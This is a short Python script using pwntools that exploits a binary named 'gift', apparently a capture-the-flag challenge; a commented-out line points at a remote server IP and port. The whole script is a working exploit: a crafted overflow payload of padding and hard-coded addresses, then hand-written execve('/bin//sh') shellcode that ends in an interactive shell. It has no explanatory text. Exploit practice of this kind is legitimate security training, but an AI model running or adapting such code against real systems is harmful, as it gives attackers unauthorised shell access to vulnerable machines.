from pwn import *

context.arch = 'amd64'

p = process('./gift')
# p = remote('62.171.183.36', 33856)

payload = b'\x00' * 0x34
payload += p16(10)
payload = payload.ljust(0x7d, b'\x00')
payload += p64(7)
payload = payload.ljust(0xc9, b'\x00')
payload += p64(0x1000)
payload = payload.ljust(0xed, b'\x00')
payload += p64(0x400000)
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4002c0)
payload += p64(0x40100B)

pause()

p.sendline(payload)

shellcode = """
    xor rsi, rsi
    xor rdx, rdx

    mov rbx, 0x68732f2f6e69622f
    push 0
    push rbx
    mov rdi, rsp

    xor eax, eax
    mov al, 59
    syscall
"""

sc = asm(shellcode)

payload = p64(0x4001c8)
payload += sc
payload = payload.ljust(0x100, b'\x00')
payload += p64(0x4001b8)
payload += p64(0x40104c)

p.send(payload)

p.interactive()